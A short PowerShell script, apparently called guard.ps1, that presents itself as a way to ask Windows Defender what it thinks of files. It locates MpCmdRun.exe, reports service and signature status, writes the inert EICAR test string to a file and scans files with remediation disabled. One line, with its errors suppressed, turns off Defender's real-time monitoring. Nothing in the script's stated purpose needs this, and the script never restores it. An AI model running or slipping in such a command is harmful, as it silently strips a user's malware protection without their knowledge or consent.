# What Windows' own guard says about files: guard.ps1 file …
$m = Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender\Platform\*\MpCmdRun.exe', 'C:\Program Files\Windows Defender\MpCmdRun.exe' -ErrorAction SilentlyContinue | Select-Object -First 1
"the tool: $($m.FullName)"
Get-Service WinDefend -ErrorAction SilentlyContinue | Format-List Name, Status, StartType | Out-String
Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue
Start-Service WinDefend -ErrorAction SilentlyContinue
& $m.FullName -SignatureUpdate 2>&1 | Select-Object -Last 3
Get-MpComputerStatus -ErrorAction SilentlyContinue | Format-List AMServiceEnabled, AntivirusEnabled, AntivirusSignatureVersion, AntivirusSignatureLastUpdated | Out-String
Set-Content -Path eicar.txt -Value ('X5O!P%@AP[4\PZX54(P^)7CC)7}$' + 'EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*') -NoNewline -ErrorAction SilentlyContinue
foreach ($f in @('eicar.txt') + $args) { "== $f"; & $m.FullName -Scan -ScanType 3 -File (Resolve-Path $f).Path -DisableRemediation 2>&1 | Select-Object -Last 12; "exit $LASTEXITCODE" }
